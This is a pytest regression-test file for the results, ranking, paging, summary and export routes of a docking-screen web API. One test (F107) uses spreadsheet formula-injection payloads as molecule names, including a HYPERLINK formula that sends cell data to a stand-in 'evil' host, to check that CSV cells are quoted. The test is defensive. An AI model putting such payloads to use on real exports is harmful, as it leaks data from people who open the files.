"""Fix cluster B6 (results, ranking, paging, summary, exports): regression tests, one block per finding.

The runs are written straight into the run store (`make_run`), so a test states exactly which numbers a screen holds and
the routes are the real ones (`make_client(app)`). Expected values are worked out by hand in the comments, never read back
from the code under test.
"""

import io
import json
import zipfile

import pytest

from ligandry.api.app import app
from ligandry.api.runstate import store
from ligandry.api.session import make_client
from ligandry.engines.base import Result


@pytest.fixture
def api(tmp_path, monkeypatch):
    monkeypatch.setenv("LIGANDRY_HOME", str(tmp_path / "home"))
    yield make_client(app), tmp_path


def make_run(scores, engines=("autodock-gpu",), ligands=None, status="done", config=None, meta=None, flex=None):
    """A finished screen in the store. `scores` maps (ligand, engine) to `(score, extras)`; `ligands` is the plan's list of
    `{"name", "smiles", ...}`; returns the run id."""
    st = store()
    cfg = {"engines": [{"engine_id": e} for e in engines], "receptor": "/x.pdbqt", **(config or {})}
    if ligands:
        cfg["ligands"] = ligands
    rid = st.create_run("fx-b6", cfg, meta=meta)
    for (ligand, engine), (score, extras) in scores.items():
        st.save_result(rid, Result(ligand, engine, score=score, extras=dict(extras or {})), flex=flex)
    st.set_status(rid, status)
    return rid


def ranks(page):
    return {r["ligand"]: r["rank"] for r in page["rows"]}


def order(page):
    return [r["ligand"] for r in page["rows"]]


def csv_rows(text):
    """The data rows of a CSV as lists, the header first, `#` comment lines dropped."""
    import csv
    return [r for r in csv.reader(io.StringIO(text, newline="")) if not (r and r[0].startswith("#"))]


def three_molecules_two_engines():
    """AutoDock-GPU energies a -9, b -8, c -7 (a is best) and GNINA CNN affinities a 3, b 6, c 9 (c is best): the engines disagree."""
    scores = {}
    for name, adg, cnn in (("a", -9.0, 3.0), ("b", -8.0, 6.0), ("c", -7.0, 9.0)):
        scores[(name, "autodock-gpu")] = (adg, {})
        scores[(name, "gnina")] = (adg, {"cnn_affinity": cnn})
    return make_run(scores, engines=("autodock-gpu", "gnina"))


# 0.2 x (1 - minmax(adg)) + 0.8 x minmax(cnn): adg normalises to a 1, b 0.5, c 0 and cnn to a 0, b 0.5, c 1, so a 0.2, b 0.5, c 0.8
SAVED = {"terms": [{"source": "autodock-gpu.score", "weight": 0.2, "direction": "lower_better"},
                   {"source": "gnina.cnn_affinity", "weight": 0.8, "direction": "higher_better"}], "method": "minmax"}


# ---- F085: a page with a recipe must not rewrite the ranks of the cached table --------------------------------------
def test_f085_a_recipe_page_leaves_the_engine_ranks_of_later_requests_alone(api):
    c, _ = api
    # AutoDock-GPU energies: a -9 is best, then b -8, c -7, d -6 (lower is better), so the engine ranks are a1 b2 c3 d4.
    rid = make_run({(n, "autodock-gpu"): (s, {}) for n, s in (("a", -9.0), ("b", -8.0), ("c", -7.0), ("d", -6.0))})
    plain = c.get(f"/api/runs/{rid}/results?limit=50").json()
    assert ranks(plain) == {"a": 1, "b": 2, "c": 3, "d": 4}
    # a recipe that calls HIGHER better reverses the order: d1 c2 b3 a4
    inverted = json.dumps([{"source": "autodock-gpu.score", "weight": 1, "direction": "higher_better"}])
    recipe = c.get(f"/api/runs/{rid}/results", params={"limit": 50, "weights": inverted}).json()
    assert ranks(recipe) == {"d": 1, "c": 2, "b": 3, "a": 4}
    # ... and nothing the recipe ranked is left behind for the next request
    after = c.get(f"/api/runs/{rid}/results?limit=50").json()
    assert ranks(after) == {"a": 1, "b": 2, "c": 3, "d": 4}
    assert c.get(f"/api/runs/{rid}/results/summary?hit_rule=top_n:2").json()["hit_names"] == ["a", "b"]
    assert c.get(f"/api/runs/{rid}/results/a").json()["rank"] == {"position": 1, "of": 4, "top_pct": 25.0}


# ---- F199: a saved ranking is the ranking of the screen -------------------------------------------------------------
def build_export(c, rid, what):
    """The files of an export zip (table.csv and table.xlsx only), name -> bytes."""
    import time
    include = {"table_csv": True, "table_xlsx": True, "record_json": False, "best_pose_sdf": False, "complexes_pdb": False,
               "report_html": False, "flex_audit_json": False}
    made = c.post(f"/api/runs/{rid}/exports", json={"what": what, "include": include})
    assert made.status_code == 202, made.text
    eid = made.json()["export_id"]
    for _ in range(200):
        doc = c.get(f"/api/exports/{eid}").json()
        if doc["status"] in ("ready", "failed"):
            break
        time.sleep(0.05)
    assert doc["status"] == "ready", doc
    zf = zipfile.ZipFile(io.BytesIO(c.get(doc["download_url"]).content))
    return {n.rsplit("/", 1)[-1]: zf.read(n) for n in zf.namelist()}


def test_f199_saving_a_ranking_makes_it_the_ranking_of_the_table_the_csv_the_workbook_the_export_and_the_report(api):
    import re
    c, _ = api
    rid = three_molecules_two_engines()
    assert order(c.get(f"/api/runs/{rid}/results?limit=50").json()) == ["a", "b", "c"]               # the engine's own order
    assert c.post(f"/api/runs/{rid}/ranking", json=SAVED).status_code == 200

    page = c.get(f"/api/runs/{rid}/results?limit=50").json()
    assert order(page) == ["c", "b", "a"] and ranks(page) == {"c": 1, "b": 2, "a": 3}                   # no preset, no weights: the saved recipe
    assert [r["combined"]["value"] for r in page["rows"]] == pytest.approx([0.8, 0.5, 0.2])
    assert page["ranking"]["source"] == "saved" and page["ranking"]["method"] == "minmax"
    assert c.get(f"/api/runs/{rid}/results/c").json()["rank"] == {"position": 1, "of": 3, "top_pct": 33.33}
    assert {e["ligand"]: e["rank"] for e in c.get(f"/api/runs/{rid}/ranking").json()["ranking"]} == ranks(page)      # the Consensus page and the table agree (AC-CONSENSUS-01)
    envelope = c.get(f"/api/runs/{rid}/results").json()
    assert [e["ligand"] for e in envelope["ranking"]] == ["c", "b", "a"]
    assert [e["pareto"] for e in envelope["ranking"]] == [True, True, True]          # a is best on energy, c on CNN, b between: nobody dominates anybody

    rows = csv_rows(c.get(f"/api/runs/{rid}/results.csv").text)
    assert rows[0][:5] == ["ligand", "combined_score", "complete", "autodock-gpu.score", "gnina.cnn_affinity"]
    assert [r[0] for r in rows[1:]] == ["c", "b", "a"] and float(rows[1][1]) == pytest.approx(0.8) and rows[1][2] == "true"

    sheet = zipfile.ZipFile(io.BytesIO(c.get(f"/api/runs/{rid}/results.xlsx").content)).read("xl/worksheets/sheet1.xml").decode()
    assert re.findall(r'<c r="A\d+"[^>]*><is><t[^>]*>([^<]*)</t></is></c>', sheet) == ["ligand", "c", "b", "a"]

    files = build_export(c, rid, {"kind": "top", "n": 2})                                               # the top two of THE ranking
    assert [r[0] for r in csv_rows(files["table.csv"].decode())[1:]] == ["c", "b"]
    assert files["table.xlsx"][:2] == b"PK"

    html = c.get(f"/api/runs/{rid}/report").text
    assert re.findall(r'<tr><td class="num">(\d*)</td><td>(\w)', html)[:3] == [("1", "c"), ("2", "b"), ("3", "a")]
    assert 'data-ranking="saved"' in html


def test_f199_a_request_that_names_its_own_recipe_wins_and_saves_nothing(api):
    c, _ = api
    rid = three_molecules_two_engines()
    c.post(f"/api/runs/{rid}/ranking", json=SAVED)
    engine_only = json.dumps([{"source": "autodock-gpu.score", "weight": 1, "direction": "lower_better"}])      # a is best again
    page = c.get(f"/api/runs/{rid}/results", params={"limit": 50, "weights": engine_only}).json()
    assert order(page) == ["a", "b", "c"] and page["ranking"]["source"] == "weights"
    assert [r[0] for r in csv_rows(c.get(f"/api/runs/{rid}/results.csv", params={"weights": engine_only}).text)[1:]] == ["a", "b", "c"]
    assert c.get(f"/api/runs/{rid}/ranking").json()["saved"]["terms"][1]["source"] == "gnina.cnn_affinity"     # the saved recipe is still there
    assert order(c.get(f"/api/runs/{rid}/results?limit=50").json()) == ["c", "b", "a"]


def test_f199_the_saved_method_is_used_unless_the_request_names_one(api):
    c, _ = api
    rid = three_molecules_two_engines()
    c.post(f"/api/runs/{rid}/ranking", json={**SAVED, "method": "rank"})
    assert c.get(f"/api/runs/{rid}/results?limit=5").json()["ranking"]["method"] == "rank"
    assert c.get(f"/api/runs/{rid}/results?limit=5&method=rrf").json()["ranking"]["method"] == "rrf"
    assert c.get(f"/api/runs/{rid}/results?limit=5&method=bogus").status_code == 422


def test_f199_ranking_a_table_does_not_compute_the_pareto_front_which_costs_n_squared(monkeypatch):
    from ligandry import consensus
    monkeypatch.setattr(consensus, "pareto_optimal", lambda *a, **k: (_ for _ in ()).throw(AssertionError("the Pareto front was computed")))
    view = plain_table(50).with_recipe([consensus.Term("autodock-gpu.score", 1.0, False)])          # lower energy is better: L0000 first
    assert [e["ligand"] for e in view.ranking][:3] == ["L0000", "L0001", "L0002"] and "pareto" not in view.ranking[0]
    assert view.rows[0]["rank"] == 1 and view.rows[49]["rank"] == 50 and view.base.rows[49]["rank"] == 50
    assert consensus.combine({"a": {"x.score": 1.0}, "b": {"x.score": 2.0}}, [consensus.Term("x.score", 1.0, False)], pareto=False)[0] == {
        "ligand": "a", "combined_score": 1.0, "complete": True, "x.score": 1.0}


# ---- F086: the ligand-efficiency recipe has its column, and higher efficiency ranks first --------------------------------
def test_f086_the_efficiency_recipe_ranks_on_ligand_efficiency_higher_first(api):
    c, _ = api
    # heavy atoms 10, 30, 7 and AutoDock-GPU energies -8, -9, -7 give LE = -score / heavy atoms = 0.8, 0.3, 1.0 kcal/(mol atom)
    plan = [{"name": "a", "heavy_atoms": 10}, {"name": "b", "heavy_atoms": 30}, {"name": "c", "heavy_atoms": 7}]
    scores = {}
    for name, adg in (("a", -8.0), ("b", -9.0), ("c", -7.0)):
        scores[(name, "autodock-gpu")] = (adg, {})
        scores[(name, "gnina")] = (adg, {"cnn_affinity": 6.0})                      # the same CNN affinity everywhere: it normalises to 0.5
    rid = make_run(scores, engines=("autodock-gpu", "gnina"), ligands=plan)
    presets = {p["id"]: p for p in c.get("/api/consensus/presets").json()["presets"]}
    assert {t["source"]: t["direction"] for t in presets["efficiency_consensus"]["terms"]}["autodock-gpu.ligand_efficiency"] == "higher_better"
    page = c.get(f"/api/runs/{rid}/results", params={"limit": 10, "preset": "efficiency_consensus"}).json()
    assert [r["complete"] for r in page["rows"]] == [True, True, True]               # the column exists for every molecule
    # energy lower-is-better 1 - (v + 9) / 2: a 0.5, b 1, c 0; LE minmax (v - 0.3) / 0.7: a 5/7, b 0, c 1; CNN 0.5 each
    # 0.4 x energy + 0.3 x LE + 0.3 x CNN: a 0.2 + 0.3 x 5/7 + 0.15, b 0.4 + 0 + 0.15, c 0 + 0.3 + 0.15
    assert order(page) == ["a", "b", "c"]
    assert [r["combined"]["value"] for r in page["rows"]] == pytest.approx([0.35 + 0.3 * 5 / 7, 0.55, 0.45])
    assert ranks(page) == {"a": 1, "b": 2, "c": 3}
    rows = csv_rows(c.get(f"/api/runs/{rid}/results.csv", params={"preset": "efficiency_consensus"}).text)       # the export has the column and the score
    column = rows[0].index("autodock-gpu.ligand_efficiency")
    assert [(r[0], r[column]) for r in rows[1:]] == [("a", "0.8"), ("b", "0.3"), ("c", "1.0")] and all(r[1] for r in rows[1:])
    sheet = zipfile.ZipFile(io.BytesIO(c.get(f"/api/runs/{rid}/results.xlsx", params={"preset": "efficiency_consensus"}).content)).read("xl/worksheets/sheet1.xml").decode()
    assert "autodock-gpu.ligand_efficiency (kcal/(mol·atom))" in sheet


def test_f086_every_recipe_can_be_built_from_a_real_table_and_the_two_catalogues_agree(api):
    from ligandry import consensus
    from ligandry.engines.presets import RECIPES
    c, _ = api
    sources = {t.source for recipe in RECIPES for t in recipe.terms}
    engines = sorted({s.split(".")[0] for s in sources})
    plan = [{"name": f"m{i}", "heavy_atoms": 12 + i} for i in range(3)]
    scores = {}
    for i, plan_row in enumerate(plan):
        for engine in engines:
            extras = {s.split(".", 1)[1]: 0.1 * (i + 1) for s in sources
                      if s.startswith(engine + ".") and s.split(".", 1)[1] not in ("score", "ligand_efficiency", "lle")}
            scores[(plan_row["name"], engine)] = (-5.0 - i, extras)
    rid = make_run(scores, engines=tuple(engines), ligands=plan)
    for recipe in RECIPES:
        page = c.get(f"/api/runs/{rid}/results", params={"limit": 10, "preset": recipe.id}).json()
        assert any(r["complete"] for r in page["rows"]), recipe.id                    # every term of every recipe is a column of the table
    for pid, terms in consensus.PRESETS.items():                                         # the fallback table agrees with the catalogue
        assert [(t.source, t.weight, t.higher_better) for t in terms] == \
               [(t.source, t.weight, t.higher_better) for t in consensus.recipe_terms(pid)], pid


# ---- F285: a term without a direction takes the server's own, never silently lower-is-better ---------------------------
def test_f285_weights_without_a_direction_take_the_servers_direction(api):
    c, _ = api
    rid = three_molecules_two_engines()
    bare = json.dumps([{"source": "autodock-gpu.score", "weight": 0.2}, {"source": "gnina.cnn_affinity", "weight": 0.8}])
    page = c.get(f"/api/runs/{rid}/results", params={"limit": 10, "weights": bare}).json()
    assert order(page) == ["c", "b", "a"]                                              # CNN affinity higher-is-better, as in SAVED
    assert [t["direction"] for t in page["ranking"]["terms"]] == ["lower_better", "higher_better"]
    # nothing says which way a count of poses is better: say so
    unplaced = c.get(f"/api/runs/{rid}/results", params={"limit": 10, "weights": json.dumps([{"source": "gnina.n_poses", "weight": 1}])})
    assert unplaced.status_code == 422 and unplaced.json()["error"]["code"] == "E_WEIGHTS"
    wrong = c.get(f"/api/runs/{rid}/results", params={"limit": 10, "weights": json.dumps([{"source": "gnina.n_poses", "weight": 1, "direction": "up"}])})
    assert wrong.status_code == 422 and wrong.json()["error"]["code"] == "E_WEIGHTS"
    saved = c.post(f"/api/runs/{rid}/ranking", json={"terms": [{"source": "gnina.cnn_affinity", "weight": 1}]}).json()["saved"]
    assert saved["terms"] == [{"source": "gnina.cnn_affinity", "weight": 1.0, "direction": "higher_better"}]
    assert c.post(f"/api/runs/{rid}/ranking", json={"terms": [{"source": "gnina.n_poses", "weight": 1}]}).status_code == 422


# ---- F100: a plain page does not read every row of the screen again -------------------------------------------------
def test_f100_a_plain_page_reads_neither_the_score_table_nor_the_results_again(api, monkeypatch):
    from ligandry.runstore import RunStore
    c, _ = api
    rid = three_molecules_two_engines()
    assert c.get(f"/api/runs/{rid}/results?limit=2").status_code == 200              # builds the shaped table once

    def boom(self, *args, **kwargs):
        raise AssertionError("every row of the screen was read again for a plain page")
    monkeypatch.setattr(RunStore, "score_table", boom)
    monkeypatch.setattr(RunStore, "results", boom)
    page = c.get(f"/api/runs/{rid}/results?limit=2&sort=ligand:desc").json()
    assert order(page) == ["c", "b"]


# ---- F090: include_failed=0 is a filter of the view, counted in `hidden` ------------------------------------------------
def make_run_with_failures():
    st = store()
    rid = st.create_run("fx-b6", {"engines": [{"engine_id": "autodock-gpu"}], "receptor": "/x.pdbqt"})
    for name, score in (("a", -9.0), ("b", -8.0)):
        st.save_result(rid, Result(name, "autodock-gpu", score=score))
    for name in ("x", "y"):
        st.save_result(rid, Result(name, "autodock-gpu", error="boom"))
    st.set_status(rid, "done")
    return rid


def test_f090_include_failed_zero_pages_only_the_molecules_that_did_not_fail(api):
    c, _ = api
    rid = make_run_with_failures()
    everything = c.get(f"/api/runs/{rid}/results?limit=2").json()
    assert order(everything) == ["a", "b"] and everything["total"] == 4 and everything["next_cursor"]
    page = c.get(f"/api/runs/{rid}/results?limit=2&include_failed=0").json()
    assert order(page) == ["a", "b"] and page["total"] == 2 and page["unfiltered"] == 4 and page["hidden"] == 2
    assert page["next_cursor"] is None                                                   # no empty page behind a cursor
    first = c.get(f"/api/runs/{rid}/results?limit=1&include_failed=0").json()
    assert order(first) == ["a"] and first["next_cursor"]
    second = c.get(f"/api/runs/{rid}/results?limit=1&include_failed=0&cursor={first['next_cursor']}").json()
    assert order(second) == ["b"] and second["next_cursor"] is None
    assert c.get(f"/api/runs/{rid}/results?limit=1&cursor={first['next_cursor']}").status_code == 422   # that cursor is for the other view


# ---- F091: a cursor belongs to its view and its molecule -----------------------------------------------------------------
def test_f091_a_cursor_of_another_view_or_of_a_molecule_that_left_is_an_error(api):
    from ligandry.results import decode_cursor, encode_cursor
    c, _ = api
    rid = three_molecules_two_engines()
    cursor = c.get(f"/api/runs/{rid}/results?limit=1").json()["next_cursor"]
    assert order(c.get(f"/api/runs/{rid}/results?limit=1&cursor={cursor}").json()) == ["b"]
    for other in ("&sort=ligand:desc", "&filter=status=done", "&q=a", "&include_failed=0"):
        refused = c.get(f"/api/runs/{rid}/results?limit=1&cursor={cursor}{other}")
        assert refused.status_code == 422 and refused.json()["error"]["code"] == "E_CURSOR", other
    gone = encode_cursor({**decode_cursor(cursor), "ligand": "no-such"})
    assert c.get(f"/api/runs/{rid}/results?limit=1&cursor={gone}").json()["error"]["code"] == "E_CURSOR"
    old_format = encode_cursor({"ligand": "a", "sort": None})
    assert c.get(f"/api/runs/{rid}/results?limit=1&cursor={old_format}").status_code == 422
    assert c.get(f"/api/runs/{rid}/results?limit=1&cursor=not-a-cursor").status_code == 422


# ---- F101: the cache of shaped tables is bounded and notices, replaced results and metadata reach it -------------------
def test_f101_the_table_cache_keeps_only_the_screens_in_use(api, monkeypatch):
    from ligandry.api import results as results_api
    c, _ = api
    monkeypatch.setattr(results_api, "CACHE_MAX_TABLES", 2)
    rids = [make_run({("a", "autodock-gpu"): (-9.0, {})}) for _ in range(4)]
    for rid in rids:
        assert c.get(f"/api/runs/{rid}/results?limit=1").status_code == 200
    assert list(results_api._CACHE) == rids[-2:]                                         # the two last used; the first two were let go


def test_f101_a_notice_a_replaced_result_and_new_metadata_change_what_the_table_shows(api, monkeypatch):
    from ligandry import runstore
    c, _ = api
    rid = three_molecules_two_engines()
    st = store()
    cell = lambda: c.get(f"/api/runs/{rid}/results?limit=10").json()["rows"][0]["engines"]["autodock-gpu"]       # noqa: E731
    assert cell()["notices"] == []
    st.add_notice(rid, {"id": "FX-1", "severity": "warning", "title": "t", "subject": {"kind": "ligand", "id": "a"}}, engine="autodock-gpu")
    assert cell()["notices"] == ["FX-1"]                                                  # a notice moved neither the result count nor its stamps
    # the host clock steps back: the result saved again carries an older stamp than the newest one of the screen, the count is the same
    import types
    newest = max(r["updated"] for r in st.results(rid))
    monkeypatch.setattr(runstore, "time", types.SimpleNamespace(time=lambda: newest - 5.0))      # the store's clock only: it uses nothing else of `time`
    st.save_result(rid, Result("a", "autodock-gpu", score=-12.0))
    assert cell()["score"]["value"] == -12.0 and c.get(f"/api/runs/{rid}/results?limit=10").json()["rows"][0]["ligand"] == "a"
    assert c.get(f"/api/runs/{rid}/results/summary").json()["per_engine"]["autodock-gpu"]["best"]["value"] == -12.0


# ---- F098: the NA-TZ reading is in the cell of the page ------------------------------------------------------------------
def test_f098_a_page_cell_carries_the_na_tz_reading_that_flags_the_row(api):
    c, _ = api
    reading = {"tz_atoms": 2, "pool": 100, "pool_near": 40, "pool_captured": 30, "na_atoms": 1, "top_run": 3, "retyped": [], "capture_A": 1.0, "near_A": 2.6,
               "top": {"min_distance_A": 0.3, "atom": 12, "n_na": 1, "captured": True, "near": True}}
    st = store()
    rid = st.create_run("fx-b6", {"engines": [{"engine_id": "autodock-gpu"}], "receptor": "/x.pdbqt"})
    st.save_result(rid, Result("m1", "autodock-gpu", score=-9.0, extras={"_details": {"na_tz": reading, "best_run": 3}}))
    st.set_status(rid, "done")
    row = c.get(f"/api/runs/{rid}/results?limit=10").json()["rows"][0]
    assert row["flags"] == ["ADG-NA-TZ-CAPTURE"]
    assert row["engines"]["autodock-gpu"]["na_tz"] == reading
    assert c.get(f"/api/runs/{rid}/results/m1").json()["engines"]["autodock-gpu"]["na_tz"] == reading


# ---- the table's score table is the one the database gives, so the CSV columns stay what they were (F100, F086) -----------------------------
def test_the_score_table_of_a_shaped_table_equals_the_one_read_from_the_database(api):
    from ligandry.api.results import table_for
    c, _ = api
    st = store()
    plan = [{"name": n, "heavy_atoms": 10} for n in "abcd"]                    # heavy atoms are known: the efficiencies exist, and stay out of the plain table
    rid = st.create_run("fx-b6", {"engines": [{"engine_id": "autodock-gpu"}, {"engine_id": "gnina"}], "receptor": "/x.pdbqt", "ligands": plan})
    st.save_result(rid, Result("a", "autodock-gpu", score=-9.0, extras={"ki_uM": 1.0, "n_poses": 100.0}))
    st.save_result(rid, Result("a", "gnina", score=-8.0, extras={"cnn_affinity": 5.0}))
    st.save_result(rid, Result("b", "autodock-gpu", error="boom"))                                   # failed
    st.save_result(rid, Result("b", "gnina", score=-7.0, extras={"cnn_affinity": 4.0}))
    st.save_result(rid, Result("c", "autodock-gpu", score=-6.0, extras={"ki_uM": 9.0}), flex={"valid": False, "flags": []})   # invalid: counts as missing
    st.mark_skipped(rid, "c", "gnina", "by your choice")                                              # skipped
    st.save_result(rid, Result("d", "autodock-gpu", score=-5.0))                                      # gnina never saw it
    st.set_status(rid, "done")
    table = table_for(rid)
    assert table.score_table() == st.score_table(rid)
    assert table.score_table(derived=True)["a"]["autodock-gpu.ligand_efficiency"] == 0.9            # 9.0 kcal/mol over 10 heavy atoms
    assert "autodock-gpu.ligand_efficiency" not in table.score_table(derived=True)["c"]               # an invalid result has no efficiency
    header = csv_rows(c.get(f"/api/runs/{rid}/results.csv").text)[0]
    assert not [h for h in header if "efficiency" in h or h.endswith(".lle")]


# ---- F087: the hit list is never silently cut ------------------------------------------------------------------------------
def plain_table(n, step=0.001, **extra):
    """n AutoDock-GPU results L0000... whose energies rise by `step` from -5.0, so L0000 is best and rank = index + 1."""
    from ligandry.results import ResultsTable
    run = {"id": "f" * 12, "status": "done", "config": {"engines": ["autodock-gpu"], **extra}, "meta": {}}
    rows = [{"ligand": f"L{i:04d}", "engine": "autodock-gpu", "status": "done", "score": -5.0 + i * step, "direction": "lower_better",
             "extras": {}, "flex": {}} for i in range(n)]
    return ResultsTable(run, rows)


def test_f087_a_rule_with_more_hits_than_the_preview_says_so_and_still_knows_every_hit():
    from ligandry.results import summary
    table = plain_table(500)
    s = summary(table, rule="top_n:300")
    assert s["hits"] == 300 and len(s["hit_names"]) == 200 and s["hit_names_truncated"] is True
    assert s["hit_gate"]["raw_hits"] == 300 and len(s["hit_gate"]["raw_hit_names"]) == 200 and s["hit_gate"]["raw_hit_names_truncated"] is True
    hits = table.hit_set("top_n:300")
    assert len(hits) == 300 and "L0249" in hits and "L0299" in hits and "L0300" not in hits          # rank 250 and 300 are hits, rank 301 is not
    small = summary(plain_table(50), rule="top_n:30")
    assert small["hits"] == 30 and len(small["hit_names"]) == 30 and small["hit_names_truncated"] is False


def test_f087_the_default_rule_of_a_big_screen_calls_hit_number_220_a_hit():
    table = plain_table(4400)                                              # no control: the top 5 %, ceil(4400 x 0.05) = 220 molecules
    assert len(table.hit_set()) == 220 and "L0219" in table.hit_set() and "L0220" not in table.hit_set()


def test_f087_pages_and_molecule_documents_say_is_hit_from_the_whole_list(api):
    c, _ = api
    rid = three_molecules_two_engines()                                    # no control: the top 5 % of 3 is one molecule, a
    page = c.get(f"/api/runs/{rid}/results?limit=10").json()
    assert {r["ligand"]: r["is_hit"] for r in page["rows"]} == {"a": True, "b": False, "c": False}
    assert [c.get(f"/api/runs/{rid}/results/{n}").json()["is_hit"] for n in "abc"] == [True, False, False]
    summary = c.get(f"/api/runs/{rid}/results/summary").json()
    assert summary["hits"] == 1 and summary["hit_names"] == ["a"] and summary["hit_names_truncated"] is False and summary["found"]["hit_names_truncated"] is False


# ---- F089: the median of an even number of scores is the mean of the middle two ---------------------------------------------
def test_f089_the_per_engine_median_is_the_statistical_median(api):
    c, _ = api
    for scores, expected in (((-2.0, -4.0), -3.0),                         # even: (-2 + -4) / 2
                             ((-1.0, -2.0, -3.0, -8.0), -2.5),             # even: (-3 + -2) / 2
                             ((-1.0, -5.0, -9.0), -5.0)):                  # odd: the middle one
        rid = make_run({(f"m{i}", "autodock-gpu"): (s, {}) for i, s in enumerate(scores)})
        per_engine = c.get(f"/api/runs/{rid}/results/summary").json()["per_engine"]["autodock-gpu"]
        assert per_engine["median"]["value"] == expected and per_engine["best"]["value"] == min(scores) and per_engine["worst"]["value"] == max(scores)


# ---- F092: what a score error does to Ki, in words that match the numbers -------------------------------------------------
def test_f092_the_ki_range_is_called_29_fold_either_way_and_860_fold_end_to_end(api):
    c, _ = api
    rid = make_run({("a", "autodock-gpu"): (-8.0, {"ki_uM": 1.37})})
    # exp(2 / RT) = 29.2 on each side and exp(4 / RT) = 855 from the low end to the high one (RT = 1.98719e-3 x 298.15 kcal/mol)
    text = c.get(f"/api/runs/{rid}/results/a/explain?field=autodock-gpu.ki_uM").json()["how_sure"]
    assert text == ("A ±2 kcal/mol score error moves Ki about 29-fold either way: 47 nM to 40 µM, "
                    "a span of about 860-fold from the low to the high end.")


# ---- F107: a spreadsheet must not run a molecule name ------------------------------------------------------------------------
def test_f107_text_cells_that_could_start_a_formula_are_quoted_and_numbers_are_not(api):
    c, _ = api
    names = ['=HYPERLINK("http://evil/?x="&A2,"click")', "+1+1", "-2+3", "@SUM(1+1)", "\t=cmd", "\r1", "L-1", "plain"]
    rid = make_run({(n, "autodock-gpu"): (-8.0 - 0.5 * i, {}) for i, n in enumerate(names)})
    rows = csv_rows(c.get(f"/api/runs/{rid}/results.csv").text)
    assert rows[0][:2] == ["ligand", "autodock-gpu.score"]
    got = {r[0]: r[1] for r in rows[1:]}
    assert set(got) == {"'" + n if n[0] in "=+-@\t\r" else n for n in names}                       # L-1 and plain are untouched
    assert sorted(got.values()) == sorted(str(-8.0 - 0.5 * i) for i in range(len(names)))          # every score is still the number it was
    exported = build_export(c, rid, {"kind": "all"})["table.csv"].decode()
    assert "'=HYPERLINK" in exported and "\n=HYPERLINK" not in exported


def test_f107_the_workbook_keeps_the_names_as_they_are():
    import re
    from ligandry.xlsx import results_xlsx_bytes
    table = plain_table(2)
    table.rows[0]["ligand"] = "=1+1"
    sheet = zipfile.ZipFile(io.BytesIO(results_xlsx_bytes(table.run, table))).read("xl/worksheets/sheet1.xml").decode()
    assert "<t xml:space=\"preserve\">=1+1</t>" in sheet and "'=1+1" not in sheet                    # an inline string is text, not a formula


# ---- F212: what the results of a screen share is read from them ----------------------------------------------------------------------
def test_f212_comparability_is_measured_and_differences_are_listed(api):
    c, _ = api
    flex = lambda mode, digest, bonds: {"mode": mode, "options_hash": digest, "free_bonds": bonds, "valid": True, "flags": []}      # noqa: E731

    def screen(first, second, versions=("1.6", "1.6")):
        st = store()
        rid = st.create_run("fx-b6", {"engines": [{"engine_id": "autodock-gpu"}], "receptor": "/x.pdbqt", "box": {"center": [0, 0, 0], "size": [20, 20, 20]}})
        for name, score, fx, version in (("a", -9.0, first, versions[0]), ("b", -8.0, second, versions[1])):
            st.save_result(rid, Result(name, "autodock-gpu", score=score, extras={"_details": {"engine_version": version, "seeds": [7]}}), flex=fx)
        st.set_status(rid, "done")
        return rid
    same = c.get(f"/api/runs/{screen(flex('flexible', 'aaaaaaaa11', 4), flex('flexible', 'aaaaaaaa11', 2))}/results/summary").json()
    assert same["found"]["comparable"] == {"protein": True, "box": True, "flexibility": True, "engine_versions": True, "seeds": True, "not_comparable": [],
                                           "text": ["same protein", "same box", "same flexibility settings", "same engine versions", "same seeds"]}
    assert same["not_comparable"] == []
    # one molecule docked rigid, with other flexibility options: two flexibility settings in one screen
    mixed = c.get(f"/api/runs/{screen(flex('flexible', 'aaaaaaaa11', 4), flex('rigid', 'bbbbbbbb22', 0))}/results/summary").json()
    comparable = mixed["found"]["comparable"]
    assert comparable["flexibility"] is False and "same flexibility settings" not in comparable["text"]
    assert len(comparable["not_comparable"]) == 1 and comparable["not_comparable"][0].startswith("2 flexibility settings in this screen")
    assert mixed["not_comparable"] == comparable["not_comparable"]                       # the page reads the top-level list
    # the engine was updated between two molecules
    updated = c.get(f"/api/runs/{screen(flex('flexible', 'aaaaaaaa11', 4), flex('flexible', 'aaaaaaaa11', 2), versions=('1.5.3', '1.6'))}/results/summary").json()
    assert updated["found"]["comparable"]["engine_versions"] is False
    assert updated["not_comparable"] == ["engine versions differ: autodock-gpu 1.5.3, 1.6"]


# ---- F096: a control the engine's file was read as unfinished for did not "fail docking" -------------------------------------------------
def test_f096_a_binder_control_flagged_unfinished_is_not_said_to_have_failed_docking():
    from ligandry.results import ResultsTable, summary
    run = {"status": "done", "config": {"engines": ["autodock-gpu"], "controls": ["ctl"], "control_roles": {"ctl": "control_binder"}}, "meta": {}}
    rows = [{"ligand": "ctl", "engine": "autodock-gpu", "status": "failed", "score": None, "code": "ADG-DLG-TRUNCATED",
             "error": "the DLG is incomplete: the engine did not finish this molecule", "extras": {}, "flex": {}}]
    rows += [{"ligand": f"L{i}", "engine": "autodock-gpu", "status": "done", "score": -6.0 - i * 0.1, "direction": "lower_better", "extras": {}, "flex": {}}
             for i in range(20)]
    gate = summary(ResultsTable(run, rows), rule="top_fraction:0.1")["hit_gate"]
    assert gate["gated"] is True and gate["failed_controls"] == ["ctl"] and gate["failed_control_codes"] == {"ctl": "ADG-DLG-TRUNCATED"}
    assert "failed docking" not in gate["reason"] and "ADG-DLG-TRUNCATED" in gate["reason"] and "earlier version" in gate["reason"]
    assert "retry the molecule" in gate["reason"] and "(ctl)" in gate["reason"]
    # any other reason a binder control is out is still a failed docking, in the words it has always had
    rows[0] = {**rows[0], "code": "ENGINE_EXIT", "error": "exit 3"}
    other = summary(ResultsTable(run, rows), rule="top_fraction:0.1")["hit_gate"]
    assert other["reason"] == "Hit calls withheld: designated positive control(s) failed docking (ctl)." and other["failed_control_codes"] == {"ctl": "ENGINE_EXIT"}


# ---- F110: the exports build their set of names once, not once per row ---------------------------------------------------------
def test_f110_csv_workbook_report_and_export_cells_do_not_rebuild_the_set_of_names_for_every_row(monkeypatch):
    import builtins
    from ligandry import exports, report, results, xlsx
    table = plain_table(300)                                                  # more rows than the 100 a set must have to be counted
    names = [r["ligand"] for r in table.rows]
    big = []

    def counting_set(*args):
        out = builtins.set(*args)
        if len(out) > 100:
            big.append(len(out))
        return out
    for module in (results, xlsx, exports, report):
        monkeypatch.setattr(module, "set", counting_set, raising=False)
    text = results.csv_text(table.run, table, names=names)
    xlsx.results_xlsx_bytes(table.run, table, names=names)
    exports._done_cells(table, names)
    report.render(table.run, {"funnel": {}, "banner": {}}, table, names=names)
